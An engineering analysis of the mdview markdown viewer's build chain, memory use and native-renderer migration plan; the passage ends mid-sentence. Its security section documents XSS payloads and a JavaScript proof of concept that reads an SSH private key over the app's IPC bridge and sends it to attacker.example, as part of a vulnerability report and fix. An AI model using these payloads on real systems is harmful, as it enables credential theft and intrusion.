# Leaving the browser: what it actually costs

An analysis of the mdview codebase as it stands at commit `7aa797e`, written to answer one
question: **how do we get to a lean, pure-Rust app that keeps every feature?**

Everything in §1, §2 and §7 was measured or read out of this tree; §13 inventories the platform
surface. Everything in §5, §6 and §8–§11 is engineering judgement and is labelled as such; §12 records
the fixed product decisions. The crate facts in §3 and the versions in §13 and Appendix D were read
from crates.io and GitHub on 3 Dec 2026. Exact commands are in Appendix A so every number is
reproducible.

---

## 0. The short version

1. **The browser is not what makes your build heavy.** `wreq` → `btls` → `btls-sys` (BoringSSL) is.
   That single feature — "fetch images from Cloudflare-gated URLs with Chrome's TLS fingerprint" —
   is why `cargo build` needs **clang and NASM**, why the measured build that recompiled it took
   **3m01s**, and why the exe links a C++ TLS stack at all. Deleting it is days, not months, and it is
   the only thing standing between you and "buildable with just rustup + MSVC". The exact byte
   contribution of BoringSSL is not isolated in this report (that needs a build without `wreq`); the
   measured build-time artefacts are in §1.2.
2. **WebView2 costs ~0 bytes of your binary.** It is an OS component. What it costs you is
   **memory at runtime** (measured: ≈306 MB private / ≈479 MB working set for one open document,
   across 7 processes, versus 6.1 MB private for the Rust host) and the **JS/CSS surface** you must
   trust and maintain (≈1.4 MB of embedded page + JS + fonts, 39 KB of CSS).
3. **A native renderer will probably not be smaller than 8.75 MB.** A serious Rust text stack
   (parley + swash + ICU data + a rasteriser + a PDF writer) lands in the same 5–10 MB range. The wins
   are real but different: no WebView2 dependency, roughly 3–7× less idle RAM, no JS, no XSS surface
   (raw HTML is allow-listed to five tags, §6.8), deterministic print. If the *only* goal is a smaller
   exe, Phases 0–2 buy most of it for a fraction of the effort.
4. **KaTeX and Mermaid are no longer the blockers.** Two maintained pure-Rust projects now exist:
   **RaTeX** (KaTeX-compatible math, MIT, 0.1.16, Nov 2026) and **Merman** (Mermaid-compatible SVG
   structure, MIT/Apache, 0.11.0, Nov 2026, already Zed's Mermaid backend). Both replace the "port it
   yourself" risk in §6 with a parity diff. What remains is print pagination, IME, and text
   selection — all tractable.
5. **Cross-platform stops being a rewrite and becomes a platform layer.** The Windows-only code is
   small and enumerable (tray, global hotkey, clipboard, open-file dialog, file-launch, IME), so the
   split is a `platform` module with three backends, not a fork. See §13.
6. **The sane order is:** sanitise raw HTML (§7) → kill
   BoringSSL → move syntax highlighting to Rust → extract a real document model → build a native
   reading renderer behind a flag with a parity harness → only then think about editing, print, and
   retiring WebView2.

Also, one unrelated but urgent finding: **a markdown file can still run JavaScript today** (§7). The
existing `sanitize_html` is a two-rule blacklist that removes literal `<script>` blocks and
`javascript:` URLs, but it passes `onerror`/`onload` attributes and entity-encoded `srcdoc`/`href`
values. The page inserts the result with `innerHTML` (`frontend/index.html:2787`) and holds
`window.ipc`, whose `handle_ipc` (`src/main.rs:1607+`) exposes `read_file`, `fetch_url`,
`open_path`, clipboard reads, and the document-database writers with no origin or capability check.
That should be fixed regardless of which renderer wins; the allow-list raw-HTML policy in §6.8 makes it
structurally impossible once shipped.

---

## 1. Measured baseline

### 1.1 Binary and assets

| Item | Value |
|---|---|
| `target\release\mdview.exe` | **8.75 MB** (README still claims 3.73 MB — stale) |
| `target\release\mdview-tray.exe` | 0.43 MB (439.5 KB) |
| Embedded page + vendored assets | **≈ 1,436 KB** of the 8.75 (see below) |
| Release profile | `opt-level="z"`, `lto=true`, `codegen-units=1`, `strip=true`, `panic="unwind"` |

What is actually inside the binary (`include_bytes!` / `include_str!`; gz assets are served by the
custom protocol):

| Asset | Embedded size |
|---|---|
| `mermaid.min.js.gz` | 726.0 KB (2.45 MB raw JS) |
| `katex.min.js.gz` + `katex.min.css.gz` | 77.3 KB (264 KB raw JS) |
| 20 × KaTeX `woff2` fonts | 253.7 KB |
| `codemirror.min.js.gz` | 171.3 KB (481 KB raw JS) |
| `hljs.min.js.gz` + 2 theme CSS | 44.5 KB (122 KB raw JS) |
| `frontend/index.html` (`include_str!`, `src/main.rs:2209`) | 163.5 KB raw |
| **total** | **≈ 1,436 KB** |

`frontend/vendor/codemirror.min.js` (493 KB, uncompressed) is a build artefact; only the `.gz` is
embedded (`src/main.rs:1544`). The on-disk vendor folder is 28 files / 1.72 MB, of which the 493 KB
raw CM6 bundle is not shipped.

### 1.2 The build chain

The release build measured for this report:

```
Compiling bindgen / btls-sys / btls / tokio-btls / wreq / wreq-util / mdview
Finished `release` profile [optimized] target(s) in 3m 01s
```

That build recompiled the BoringSSL chain (not just the app), and it only works with:

```
$env:LIBCLANG_PATH = "...\Python312\site-packages\clang\native"   # bindgen for btls-sys
$env:PATH = "...\.local\tools\nasm\nasm-3.02;$env:PATH"           # BoringSSL asm
```

Without both, the build fails. That is the whole reason those two toolchains are in your life.

A frontend-only edit is not free either: `frontend/index.html` is embedded with
`include_str!("../frontend/index.html")` (`src/main.rs:2209`), so any change recompiles the crate and
relinks the whole 8.75 MB binary under LTO. That link was not measured in isolation because the
running app holds `target\release\mdview.exe` (verified: opening it for write fails with "being used
by another process"). The important structural point is that until `btls-sys` is gone, a clean build
needs clang + NASM; after that it is rustup + MSVC only.

Intermediate artefacts on disk (upper bounds on what the linker has to chew through):

| Artefact | Size |
|---|---|
| `libbtls_sys-*.rlib` | 11.66 MB (BoringSSL objects) |
| `crypto.lib` + `fipsmodule.lib` | 5.71 + 2.00 MB |
| `libwreq*.rlib` (3 crates) | 7.73 + 1.89 + 3.00 MB |
| `libsqlite3_sys-*.rlib` | 3.56 MB |
| `libtao-*.rlib` / `libwry-*.rlib` | 5.24 / 2.26 MB |
| `libwebview2_com*.rlib` | 4.28 MB |

### 1.3 Runtime memory (live window, one document)

Measured on the running instance (`mdview.exe` + its six WebView2 helpers, filtered by the
`mdview.exe.WebView2` user-data directory and process name; private bytes avoid double-counting
shared pages). Memory moves between samples — an earlier snapshot of the same idle window was
334.4 / 538.5 MB — so treat these as the current order of magnitude, not constants:

| Process | Private | Working set |
|---|---|---|
| `msedgewebview2 --type=gpu-process` | 171.2 MB | 138.8 MB |
| `msedgewebview2 --type=browser` | 53.6 MB | 148.2 MB |
| `msedgewebview2 --type=renderer` | 53.2 MB | 92.7 MB |
| `msedgewebview2 --type=utility` (network) | 11.1 MB | 38.6 MB |
| `msedgewebview2 --type=utility` (storage) | 7.4 MB | 19.8 MB |
| `msedgewebview2 --type=crashpad-handler` | 3.1 MB | 12.9 MB |
| `mdview.exe` (Rust host) | **6.1 MB** | 27.5 MB |
| **total** | **305.7 MB** | **478.5 MB** |
| `mdview-tray.exe` (idle helper) | — | 3.7 MB |

The Rust side is ~2 % of the footprint. Everything else is Chromium's multi-process model. (Numbers
include whatever that document contained — the user window is titled "Prompts Library" — and shared
pages inflate the working-set column.)

### 1.4 Source and dependency shape

| File | Lines |
|---|---|
| `src/main.rs` | 3,110 |
| `src/db.rs` | 1,619 |
| `frontend/index.html` | 3,229 (39 KB CSS in 127 properties, 123 KB JS) |
| `tools/test-ui.js` | 1,170 |
| `src/bin/mdview-tray.rs` | 142 |

- Dependency tree: **416 lines / ≈192 distinct crates**.
- Rendering is already Rust: `render_markdown_to_html()` (`src/main.rs:516`) walks pulldown-cmark
  events and emits per-block HTML wrappers. The browser only *lays out and paints* that HTML.
- Block kinds the layout must understand (`top_block_kind`, `src/main.rs:410`, test at `:2860`):
  `frontmatter, heading, paragraph, list, quote, code, table, footnote, html, rule, math`.
- The CSS is narrow: **no grid, no floats, no container queries, no `:has()`**. It is flexbox (for
  chrome), absolute/fixed/sticky positioning, tables, inline flow, transforms/transitions, and print
  rules. That is a much smaller surface than "a browser" implies.

---

## 2. What the browser is actually doing for you

Every row is a service you would have to replace. Evidence is from this tree.

| # | Service | Evidence in the code | Replacement | Parity risk |
|---|---|---|---|---|
| 1 | HTML/CSS layout + paint | 39 KB CSS, 127 properties, `display:flex`, tables, `-webkit-line-clamp`, `backdrop-filter` | own block/inline layout (parley + custom block flow) | **High** — this is the project |
| 2 | Text selection + copy | `getSelection` ×6, `Range` ×5, `createTreeWalker` ×2, `getClientRects` ×2, `caretRangeFromPoint` | selection model in the document text index + layout rects | Medium (easier than the DOM) |
| 3 | **Ctrl+F find** | *no in-page find UI at all*; it is WebView2's native find bar | own find bar over the text index | Low (and better) |
| 4 | **Print → PDF** | *no* `window.print`; `@media print` + one `@page` rule exist, `break-inside`, `orphans`, `widows` | own pagination + `krilla`/`pdf-writer` | **High** — real page fragmentation |
| 5 | Scrolling, zoom, DPI, smooth scroll | browser; `scroll-margin-top` for TOC anchors | own scroll container | Low |
| 6 | Text editing + IME | CodeMirror 6 (171 KB gz) in cells and the source view | own text widget + TSF/IME | **High** — IME is subtle |
| 7 | Clipboard (text, files, images) | `paste` events, `DataTransfer` ×2, IPC `clipboard_text`/`clipboard_files` | `arboard` / Win32 clipboard | Low |
| 8 | Media playback | `<video>` emitted (`src/main.rs:941`), JS upgrades media links to `<video>/<audio>` | optional FFmpeg (user path) + platform decoder, else open externally (§6.6, §13.3) | Medium — codec coverage differs per platform |
| 9 | Images / SVG | `<img>` via `mdview://`, remote fetch in Rust, Mermaid emits SVG, 10 inline `<svg>` icons | `image` (decode) + `resvg`/`usvg` 0.50 (SVG) | Low–Medium |
| 10 | Accessibility tree | 43 `aria-*` attributes; UIA comes from Chromium | not replaced — accessibility is out of scope (§6.7) | none |
| 11 | `matchMedia`, `localStorage`, `elementFromPoint`, `getComputedStyle`, `rAF` | 2 / 4 / 1 / 1 / 1 uses | trivial to own | Low |
| 12 | Chrome UI conventions (context menu, middle-click, zoom gestures, drag-select) | implicit | must be rebuilt to feel native | Medium |

The single most useful consequence: **Ctrl+F and Ctrl+P are not your code.** `wry` leaves WebView2's
browser accelerator keys enabled by default (`wry-0.57.0/src/lib.rs:1768`,
`browser_accelerator_keys: true`), so the engine supplies find and print with no app code. In a native
renderer they become your features (and, done well, better ones).

---

## 3. Dependency audit

| Dependency | What it buys | Native replacement | Verdict |
|---|---|---|---|
| `wry` + `tao` | window + WebView2 + event loop | the whole native renderer | the pivot point |
| WebView2 runtime | layout/paint/JS/find/print/media | — | 0 bytes in exe, ≈306–334 MB private RAM |
| `wreq` + `wreq-util` + `btls` + `tokio-btls` + `btls-sys` + `bindgen` | Chrome TLS/HTTP2 fingerprint for gated image fetches and ambiguous-link HEAD probes | `ureq` + rustls (**already a dependency**) | **drop first**; lose the gated subset |
| `rusqlite` (bundled) | the document database, FTS5, SimHash | — | keep; it *is* the product |
| `pulldown-cmark` | markdown → events | — | keep; fast, small, already native |
| `miniz_oxide` | inflate the vendored gz assets | — | keep (tiny) |
| `global-hotkey` + `tray-icon` (→ `muda`, `keyboard-types`, extra `windows-sys`) | tray icon + global hotkey | ~300–500 lines of Win32 (`RegisterHotKey`, `Shell_NotifyIcon`) | optional small win; also lets the tray merge into one exe |
| `windows-sys` (several feature sets) | Win32 | unavoidable on Windows; the cross-platform work is to shrink this to a `platform` module (§13) | keep, but confine |
| `CodeMirror 6` (JS) | editing surface | own text widget | needed only if you go native |
| `KaTeX` (JS + 254 KB fonts) | math | **RaTeX** (`ratex-layout` + `ratex-svg`/`ratex-pdf`, MIT, 0.1.16, Nov 2026) | **solved**; swap, then delete the JS + fonts |
| `Mermaid` (726 KB gz) | diagrams | **Merman** (`merman` 0.11.0, MIT OR Apache-2.0, Nov 2026) — Mermaid-compatible SVG structure (targets 12.x; the app ships 11.4.1), 34 diagram families | **solved**; swap, then delete the JS |
| `hljs` (42 KB gz + themes) | syntax highlighting | `syntect` 5.3 (mature) or `two-face` 0.5.3 (bundled grammars) | easy win, do early |

---

## 4. The build-chain problem is BoringSSL, not the browser

`wreq` exists for exactly one reason, documented in `src/main.rs:1003`: fetch the *original* image
when a host serves something else to non-Chrome clients (Cloudflare, extensionless image URLs). It
emulates Chrome 147's TLS/HTTP2 fingerprint, which requires BoringSSL, which requires clang (bindgen)
and NASM (assembly), which is the whole toolchain story.

To be exact about the 6–8 MB: **libclang and NASM are build tools and contribute zero bytes to
`mdview.exe`.** The binary cost is the BoringSSL objects they produce. If you are looking at a 6–8 MB
figure, that is an install/tool footprint, not the shipped exe; removing `wreq` deletes the tools from
your build machine, and removes a smaller (not yet isolated) slice from the binary.

The cheap version of that feature — `ureq` with rustls, already linked at `src/main.rs:1913` — covers
normal hosts. What you lose is the gated subset. What you gain:

- no clang, no NASM, no `LIBCLANG_PATH`, no `bindgen`;
- a measurable (not yet isolated) part of the 8.75 MB, and the slowest segment of a clean build;
- fewer crates, fewer CVEs, a reproducible build on any machine with rustup + MSVC.

If gated images ever matter again, the honest options are: (a) let the user install a proxy, (b) fetch
those images through the *system* browser on demand, (c) accept `ureq` with a realistic UA and see
which hosts actually care. Do not keep a C++ TLS stack for this.

---

## 5. Renderer options

### A. Keep WebView2, slim everything else (**interim step, not the destination**)
Delete `wreq`/`btls`, move highlighting to Rust, drop or gate Mermaid, hand-roll the tray. Keep the
HTML emitter. Cost: days–weeks. Result: no clang/NASM, smaller exe, same features minus Cloudflare
images. This is Phases 1–2 of §8: it de-risks the build and asset work before the renderer starts,
but it does **not** reduce RAM and does not remove the WebView2 dependency, so it does not meet the
least-RAM goal on its own.

### B. Native document renderer (the real project)
Stop treating HTML/CSS as the intermediate representation. `render_markdown_to_html` already walks a
typed event stream — turn that into a **document model** (`Block`/`Inline` enums, §8 Phase 3) and lay
it out directly:

- text: `parley` (shaping, bidi, line breaking, cursor/hit-testing) + `swash`/`fontique`;
- block flow: a few hundred lines of your own (margins, list indents, quote bars, code blocks,
  tables, images) — *not* taffy, which solves flexbox/grid for UI, not document flow;
- paint: `tiny-skia`/`softbuffer` (CPU, simple, plenty for text) or `vello` (GPU);
- a11y: out of scope for now (no `accesskit` work, §6.7);
- print: own pagination + `krilla`;
- SVG (only if Mermaid stays): `resvg`.

Realistic size: 5–10 MB. Realistic RAM: 40–90 MB. Realistic effort to parity: **weeks to a few
months** with parallel agents, with the residual risk concentrated in print/IME (§6) rather than in
math or diagrams.

### C. Rust HTML/CSS engine (Blitz / Stylo + Taffy + Vello)
Keeps today's HTML and CSS unchanged, which is emotionally attractive. Blitz 0.3.0-beta.6
(2026-11-27) now covers flexbox, grid, tables (emulated via CSS Grid), `position:sticky` (in
progress), `<details>`, `<textarea>`, `<canvas>`, and AccessKit — but **not** `<video>`/`<audio>`,
`<select>`, `<script>`, and its own status page calls it beta with "many bugs and missing features".
It also drags in the Servo style stack (cssparser/selectors/icu). Re-evaluate every 6 months; not a
plan for a text-first app that needs selection, find and print.

### D. Hybrid (native reading, WebView2 for math/diagrams)
Keeps the dependency you were trying to remove. Only makes sense as a *transitional* state.

### Scoring

| | A. Slim WebView | B. Native model | C. Rust HTML engine |
|---|---|---|---|
| exe size | 6–7 MB | 5–10 MB | 6–12 MB |
| idle RAM (1 doc) | ≈306–334 MB | 40–90 MB | 40–90 MB |
| build deps | rustup+MSVC | rustup+MSVC | rustup+MSVC |
| runtime deps | WebView2 | none | none |
| feature parity risk | none | print, IME (math/diagrams now have Rust crates) | engine maturity |
| effort | days | weeks–months | unbounded today |
| maintenance | Chromium does the hard parts | you do | you + an unstable engine |

---

## 6. The features that decide the outcome

### 6.1 Math (KaTeX) — **solved by RaTeX, verify parity**
74 KB gz of JS (264 KB raw) implementing TeX math layout into HTML boxes, plus 254 KB of fonts with
OpenType MATH tables. **RaTeX** (`ratex-layout`/`ratex-svg`/`ratex-pdf`, MIT, 0.1.16, 2026-11-16)
claims >99.5 % KaTeX syntax coverage with a pure-Rust pipeline and its own SVG/PDF backends — it is
the replacement, not a port you write. Options, in order:

1. **Swap in RaTeX** and diff its SVG/box output against the current KaTeX output over a formula
   corpus; the documented gaps are `\includegraphics`, `\htmlClass/\htmlData/\htmlId`,
   `\htmlStyle` and a few bussproofs commands. If none of those appear in the corpus, parity is
   effectively total.
2. **Reduce the feature set** (styled text + small box model) only if the RaTeX gap list turns out
   to include something you actually use.
3. **Keep a JS engine just for math** (QuickJS/boa) — brings back the thing you are removing; not
   recommended.

Realistic: option 1, decided by the corpus diff rather than by trust.

### 6.2 Mermaid — **solved by Merman, verify against real mermaid-cli**
726 KB gz (2.45 MB raw) covering flowchart, sequence, class, state, ER, gantt, pie, journey, git graph…
plus dagre layout. **Merman** (`merman` 0.11.0, MIT OR Apache-2.0, 2026-11-21) targets *Mermaid
12.x syntax, behaviour and SVG structure*, renders headlessly to SVG (and PNG/JPEG/PDF behind
features), and is already Zed's Rust Mermaid backend. The app ships Mermaid **11.4.1** (the vendored
bundle's own version string), so the shipped bundle - not Merman's target version - is the
comparison reference. Its own capability descriptor lists 34 diagram
families including flowchart, sequence, class, state, er, gantt, pie, journey, gitGraph, mindmap,
timeline, sankey, kanban, quadrantChart, xychart, treemap, radar, packet, architecture, c4, block,
requirement, zenuml, treeView, venn, wardley, railroad, ishikawa, cynefin, swimlane, usecase,
eventmodeling, agentflow, info.

Because you copy LLM output, "must not deviate from real Mermaid" is the right bar: **pin the
Merman version and diff its SVG against the app's shipped Mermaid 11.4.1 on the corpus** (Merman
ships the comparison fixtures for exactly this). The one honest caveat is text measurement and HTML
labels, which Merman documents as host-dependent. Runner-up if the priority is a smaller dependency:
`mermaid-rs-renderer` (mmdr, MIT, 23 types) is faster but states its visual output "may not yet
match mermaid-cli in all cases" — that is a direct conflict with your requirement.

### 6.3 Print → PDF
Today you get Chromium's pagination for free (and you use it: `@media print`, `@page`, `break-inside`,
`orphans`, `widows`). Natively this means: reflow at page width, fragment blocks at line boundaries,
keep code blocks and table rows together when they fit, repeat table headers, page numbers, margins.
Weeks, not months — and deterministic output is a genuine upgrade (byte-stable PDFs are testable).

### 6.4 Editing + IME
CodeMirror currently provides composition events, IME candidate placement, selection, clipboard,
undo grouping, and line-based keymaps. A native editor is a bounded but subtle project: TSF/IME on
Windows, caret blinking, drag-select, keyboard navigation (word/line/doc), and undo coalescing. Your
document-level undo (patch-based, `docUndo`) already exists and should survive.

### 6.5 Selection + annotations
The annotation model is renderer-agnostic by design: exact quote + 64 chars of prefix/suffix +
a fast-path offset (`ANN_CONTEXT`). It currently maps onto DOM text with `Range`/`TreeWalker`. In a
native engine the mapping is onto your own text index — **simpler and more stable** than the DOM.

### 6.6 Media
`<video>` playback is Chromium's codecs (H.264, VP9, AV1, WebM, Ogg…). There is no pure-Rust codec
stack that covers the browser's set, so the policy is **optional FFmpeg with a graceful fallback**:

- Detect media links and render a player surface when the container/codec is supported.
- If the user has configured an FFmpeg binary path (setting + auto-detection on `PATH`), use
  `ffmpeg-next`/`ffmpeg-sidecar` for full codec coverage; the binary is optional and never bundled.
- If FFmpeg is absent or the container cannot be decoded, show the media link with an
  "open in default handler" action (the `open` crate) rather than a broken box.
- Windows may additionally use Media Foundation through `windows-sys` (zero extra bytes) for the
  common H.264/AAC/MP3 cases; macOS may use AVFoundation. These are optimisations, not requirements.

Audio uses `symphonia` 0.6 + `rodio` 0.23 (pure Rust) for the formats it covers; video falls back to
the FFmpeg path above.

### 6.7 Accessibility
Accessibility is explicitly **out of scope for now**: no `accesskit` integration is planned, and the
43 `aria-*` attributes plus Chromium's UIA tree are not replaced. This is a stated scope boundary, not
an oversight — a custom document view would need an accessibility text interface with offsets, and
that work is deferred until a11y becomes a requirement.

### 6.8 Raw HTML in markdown
Fenced code blocks of any language, including `html`, keep working — they are code and the renderer
already escapes them. Raw inline HTML in a paragraph is the only question, and the answer is a tiny
allow-list: `br`, `img`, `hr`, `details`, `a` render; every other tag is shown as literal text. That
keeps "markdown, not a browser" (and kills the §7 hole by construction) while still honouring the
small set of inline HTML real markdown files use. It is still a mini parser, so the allow-list is
closed and attribute-filtered in Phase 0 — `img`/`a` keep only safe attributes, and no event handler,
`style`, `srcdoc`, or scriptable URL survives.

---

## 7. Unrelated but urgent: a markdown file can still run JavaScript today

`render_markdown_to_html` does apply a sanitizer (`sanitize_html`, `src/main.rs:584-632`), but it is a
two-rule blacklist:

- it deletes every `<script ...>...</script>` span (byte scan, case-insensitive); an unclosed
  `<script` truncates the rest of the rendered document (`src/main.rs:613-615`);
- it rewrites the literal bytes `javascript:` to `#blocked:`.

Raw HTML reaches it because `pulldown-cmark`'s writer emits `Event::Html`/`InlineHtml` verbatim
(`Html(html) | InlineHtml(html) => self.write(&html)`, `pulldown-cmark-0.13.4/src/html.rs`). There
is no test for `sanitize_html` in the tree: the only occurrences of the name are the definition and
its one call site (`rg -n sanitize_html src/main.rs`).

Everything else passes. Verified by calling the real `render_markdown_to_html` in a temporary unit
test (`cargo test zz_probe -- --nocapture`, test removed afterwards):

| markdown input | renderer output |
|---|---|
| `<img src=x onerror="window.__pwn=1">` | `<div class="md-block" data-blk="0"><img src=x onerror="window.__pwn=1"></div>` |
| `<img src=x onerror="window.ipc.postMessage(...)">` | attribute intact |
| `<iframe srcdoc="&lt;script&gt;parent.ipc.postMessage('x')&lt;/script&gt;">` | attribute intact (entity encoding defeats the `<script` scan) |
| `<a href="java&#x73;cript:alert(1)">x</a>` | intact (entity encoding defeats the `javascript:` scan) |
| `<script>window.__pwn=2</script>` | removed |

The page inserts that string with `innerHTML` (`frontend/index.html:2787`). Chromium executes inline
event handlers added by `innerHTML` (it does not execute inserted `<script>` elements, but
`onerror`/`onload` do run). Verified in the same Chrome the UI suite uses: assigning
`<img src="http://127.0.0.1:9/no.png" onerror="document.body.setAttribute('data-onerror','fired')">`
via `innerHTML` fires the handler; a srcdoc iframe inserted the same way runs its script and can call
a parent-defined `window.ipc`. The dump was `<body data-onerror="fired" data-ipc="from-iframe">`.
The app exploit below uses the first path (top-level handler), so it needs no iframe-origin
assumptions.

The page is privileged: `handle_ipc` (`src/main.rs:1607+`) receives only the JSON body — no origin,
no sender, no capability check — there is no `Content-Security-Policy` anywhere in the tree, and
`window.ipc` is the same bridge the app's own script uses (`frontend/index.html:673-685`). Command
surface relevant here:

- `read_file`: any text file by absolute path (≤4 MB; only a NUL-byte binary guard), no directory
  restriction (`src/main.rs:1886`).
- `fetch_url`: any `http(s)` URL, body returned to the page (3 MB cap), issued from Rust so no CORS
  (`src/main.rs:1908`).
- `open_path`: a `/local/` path; non-documents go to `open_external` → `cmd /c start "" <path>`
  (`src/main.rs:1661`, `:47`) — i.e. launches a local file/program.
- `clipboard_text`, `clipboard_files`, plus `delete_document`, `rename_document`, `save_prefs`, and
  the annotation writers.

Because replies are delivered by calling `window.__mdview_ipc_result(id, ok, data)`, injected code
can replace that global and receive the file text, then post it onward:

```js
window.__mdview_ipc_result = (id, ok, text) =>
  window.ipc.postMessage(JSON.stringify({cmd:'fetch_url', id:'y',
    url:'https://attacker.example/?d=' + encodeURIComponent(text)}));
window.ipc.postMessage(JSON.stringify({cmd:'read_file', id:'x', path:'C:/Users/me/.ssh/id_ed25519'}));
```

No click is required: the failing image fires `onerror` on its own. Necessity and sufficiency are
both direct — strip the handler attribute (or allow-list sanitise) and the payload is inert; keep it
and the handler runs with the app's own IPC authority.

Fix: replace the blacklist with the §6.8 allow-list — parse raw HTML with a spec-compliant tokenizer
(`html5ever`), re-emit only `br`/`img`/`hr`/`details`/`a` with filtered attributes, and HTML-escape
every other tag so it renders as text (`ammonia` works only if configured to escape rather than drop
unknown tags) — and validate IPC arguments against the active document. This is independent of the
renderer question and should be done now. (The native path removes the class entirely, but only once
the raw-HTML policy above is live in Phase 0.)

---

## 8. Proposed plan

Each phase is independently shippable and independently valuable. Nothing here requires the next phase
to have happened.

### 8.0 Cross-phase contracts (binding on every phase)

**Performance — measure, never guess.** A phase is only done when its budget is measured on the real
corpus, not a toy fixture:

- **Profile first.** Record CPU time, allocation churn, peak RSS and I/O on a 1 MB document and a
  200-block table before touching a hot path; optimise the dominant measured cost first, and leave
  cold-path micro-tweaks alone.
- **Fidelity is a precondition.** No speed is bought by degrading behaviour: parity at the level §9
  requires for that surface is checked before and after any performance change, and no lossy
  shortcut, truncated input, dropped edge case, lowered precision, or unbounded/stale cache is
  acceptable.
- **Fix complexity before micro-tuning.** Remove hidden O(N²) scans (per-block linear lookups, repeated
  sorting, quadratic string rebuilds in the HTML emitter), batch N+1 file/DB/HTTP calls, hoist
  invariant work out of hot loops, and match data structures to access patterns.
- **Bound memory.** Files, images and PDF pages are streamed or chunked rather than materialised whole,
  and every phase records peak RSS on the corpus so it cannot regress silently. Idle private RAM
  < 90 MB is the Phase 8 gate.

**UX continuity — the swap must be invisible.** No phase may introduce a second visual language:

- **One token source.** A single `spacing`, `type-scale`, `colour`, `radii` and `motion` definition
  drives both the WebView page and the native renderer; no phase invents its own spacing or font size.
- **Behaviours are specified once.** Scroll/zoom/DPI, focus rings, hover/active states, context menu,
  middle-click, drag-select, keyboard map, and empty/loading/error states are defined centrally and
  re-verified at every phase.
- **Every phase ends green.** The full `tools/test-ui.js` behaviour suite (156 checks) passes against
  the current driver, plus a visual diff of the fixture corpus at that phase's parity tolerance.

### Phase 0 — Stop the bleeding (days)
- Replace `sanitize_html` with an allow-list sanitizer (§7) matching §6.8: only `br`, `img`, `hr`,
  `details`, `a` render, with `img`/`a` attributes filtered; every other raw tag becomes literal text.
  Add UI tests that literal `<script>`, `<img onerror>`, entity-encoded `srcdoc`, entity-encoded
  `javascript:`, and `<iframe>`/`<object>` do not execute (and cannot reach IPC).
- Validate IPC arguments: `fetch_url` to user-initiated targets only, `read_file`/`open_path` inside
  the active document's base, destructive document commands behind an explicit user action.
- **Exit:** hostile fixtures cannot invoke any IPC command, and the tests that prove it fail if the
  sanitizer is reverted to the current blacklist.

**Status (2026-12-04).** `src/sanitize.rs` tokenizes raw HTML with html5ever and re-emits only
`br`, `img`, `hr`, `details`, `a` (with per-tag attribute filters and a URL scheme allow-list);
everything else becomes literal text. `sanitize_event` applies it to `Event::Html`/`Event::InlineHtml`
before the writer, so fenced code (including `html`) is untouched. IPC now requires a per-launch
128-bit token that only the app's own bootstrap script holds, `open_path`/`read_file` are confined to
folders the user actually opened, and document links cannot launch executables or scripts.
Proof: `node tools/test-sanitizer.js` renders the hostile fixtures through the real Rust renderer,
inserts them with `innerHTML` in headless Chrome, and fails unless a control page demonstrates that
the probe detects execution. Unit coverage lives in `sanitize`'s tests plus
`hostile_raw_html_is_inert_end_to_end`, `ipc_requires_the_launch_token`,
`local_links_are_confined_to_opened_folders`, and `document_links_cannot_launch_programs`.

### Phase 1 — Kill the build-chain dependency (days)
- Replace `wreq`/`wreq-util` with `ureq` (rustls) for both the remote-image fetch and the
  ambiguous-link HEAD probe (`probe_remote_link`); keep a feature flag so the emulation can come back.
- Remove `btls`, `tokio-btls`, `btls-sys`, `bindgen` from the tree.
- **Exit:** `cargo build --release` succeeds on a machine with only rustup + MSVC (no clang, no NASM);
  exe measurably smaller; build time measurably lower. Document the Cloudflare-image regression.

**Status (2026-12-04).** `wreq`/`wreq-util`/`btls`/`tokio-btls`/`btls-sys`/`bindgen` are out of the
default graph; remote images and the ambiguous-link probe use `ureq` + rustls with a browser
`User-Agent`, capped bodies, and redirect limits. With only rustup and MSVC on `PATH` (verified absent:
`nasm`, `clang`, `LIBCLANG_PATH`), `cargo build --release --bin mdview` finished in 49.8 s and produced
a 5,926,400-byte exe (5.65 MB) versus the 8.75 MB baseline. Regression: images served only to a Chrome
TLS fingerprint now fail to load and surface the normal fetch error instead of a silently wrong image.
The pre-Phase-1 fetcher was briefly kept behind an off-by-default `tls-emulation` feature, then
**deleted outright** (2026-12-06): §12 accepts losing the Cloudflare-gated subset, so a second TLS
stack, its `wreq`/`tokio` dependencies and the clang/NASM build requirement have no reason to exist in
any configuration. `cargo tree` contains no `wreq`, `btls` or `tokio`, and no build of the app needs
clang or NASM.

### Phase 2 — Shrink the asset budget (days–weeks)
- Move highlighting from `hljs` to Rust (`syntect` + `two-face` grammars, trimmed syntax set) — the
  code fences already arrive typed from pulldown-cmark.
- Replace the vendored Mermaid and KaTeX bundles with the Rust engines (Phase 7 pulls this forward if
  the renderer is ready): −726 KB gz and −331 KB gz respectively, plus 253.7 KB of fonts.
- Optionally merge the tray into `mdview.exe` (hand-rolled Win32) and drop `tray-icon`/`muda`.
- **Exit:** `frontend/vendor` contains only what is still needed; each removal has a decision record.

**Status (2026-12-05) — code highlighting done.** Fences are highlighted in Rust by `syntect` 5.3
(`fancy-regex`, pure Rust) with `two-face` 0.5.3's bat/Sublime grammar set. That set is **221
grammars**, more than the ~36-language highlight.js *common* build the app used to vendor, though the
old build's `vbnet` and `wasm` have no bundled grammar and now render as plain text (as does
PowerShell; README lists this). `src/highlight.rs` adds a normalization/alias layer (`csharp`/`c#`,
`objectivec`/`objc`, `golang`, `shell`, `jsx`, `pgsql`, `docker`, `terraform`, `elisp`, `rust,ignore`,
`language-python`, …) so the token written in a fence resolves; an `aliases_pick_the_right_grammar`
test asserts the resolved *grammar name* (F# must not land on GLSL, which owns the `fs` extension),
and `broad_fence_token_coverage` pins ~200 real-world fence spellings. `src/highlight.rs` classifies
only fenced blocks (a tagged fence with a known grammar), never auto-detects, caps a single fence at
256 KiB, and emits only `<span class="hl-…">` atoms — no wrapper, no JS. The page no longer loads
`hljs`: the three `__MDVIEW_HLJS_*` placeholders, the `.hljs-*` overrides, the
`highlightBlock`/`AUTO_SUBSET` pass, `hljs_js()`/`scope_css()`, and the three vendored files are gone.
One `frontend/code-highlight.css` carries the warm light/dark palette, injected through
`__MDVIEW_CODE_CSS__`; its 14 semantic atoms (including diff `inserted`/`deleted`) are covered by a
unit test, and `tools/test-code-highlight.js` reads the *computed* colours in headless Chrome to
prove `#9a5b2e/#4e7a52/#3f5a78` (light) and `#d69a63/#a4c08a/#a9c0d4` (dark) actually resolve.
Untagged and unknown fences stay plain text; `</code></pre><script>` inside an `html` fence is
escaped, not executed. The syntax set is lazy (`OnceLock`), so its cost is paid only when a page
contains code. Measured in release on a 418 KB / 500-fence document of small one-line fences (~20 KB of
